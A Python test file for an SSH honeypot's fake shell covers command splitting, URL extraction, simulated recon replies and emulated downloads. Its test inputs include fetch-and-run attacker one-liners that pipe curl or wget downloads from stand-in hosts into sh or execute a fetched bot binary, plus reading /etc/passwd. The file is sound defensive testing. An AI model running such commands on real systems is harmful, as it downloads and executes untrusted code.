from honeynest_sensor.ssh.shell import FakeShell, extract_urls, split_commands


def test_split_commands_respects_quotes():
    assert split_commands("cd /tmp; wget http://x/a.sh && sh a.sh | tee log") == [
        "cd /tmp",
        "wget http://x/a.sh",
        "sh a.sh",
        "tee log",
    ]
    assert split_commands("echo 'a;b' && echo \"c|d\"") == ["echo 'a;b'", 'echo "c|d"']
    assert split_commands("   ") == []


def test_extract_urls():
    line = "cd /tmp; wget http://1.2.3.4/x.sh; curl -O https://evil.example/b|sh"
    assert extract_urls(line) == ["http://1.2.3.4/x.sh", "https://evil.example/b"]


def test_basic_recon_commands():
    sh = FakeShell(hostname="web01")
    assert sh.handle("whoami") == "root\n"
    assert "uid=0(root)" in sh.handle("id")
    assert "web01" in sh.handle("uname -a")
    assert "root:x:0:0" in sh.handle("cat /etc/passwd")
    assert sh.handle("nonexistentcmd") == "-bash: nonexistentcmd: command not found\n"
    assert sh.history == ["whoami", "id", "uname -a", "cat /etc/passwd", "nonexistentcmd"]


def test_cd_and_prompt():
    sh = FakeShell(hostname="h")
    assert sh.prompt == "root@h:~# "
    sh.handle("cd /tmp")
    assert sh.cwd == "/tmp" and sh.prompt == "root@h:/tmp# "
    assert "No such file" in sh.handle("cd /nope")


def test_download_attempts_never_fetch():
    sh = FakeShell()
    out = sh.handle("wget http://203.0.113.5/bot.arm7 -O /tmp/b; chmod +x /tmp/b; /tmp/b")
    assert "Resolving 203.0.113.5" in out
    assert "curl: (6)" in sh.handle("curl -fsSL https://x.example/i.sh | sh")


def test_prefix_stripping_and_exit():
    sh = FakeShell()
    assert sh.handle("sudo whoami") == "root\n"
    assert sh.handle("LANG=C busybox id").startswith("uid=0")
    sh.handle("exit")
    assert sh.exited


def test_hostile_input_is_bounded():
    sh = FakeShell()
    out = sh.handle("echo " + "A" * 100_000)
    assert len(out) <= 4200
    sh.handle("echo 'unterminated")  # shlex error must not raise
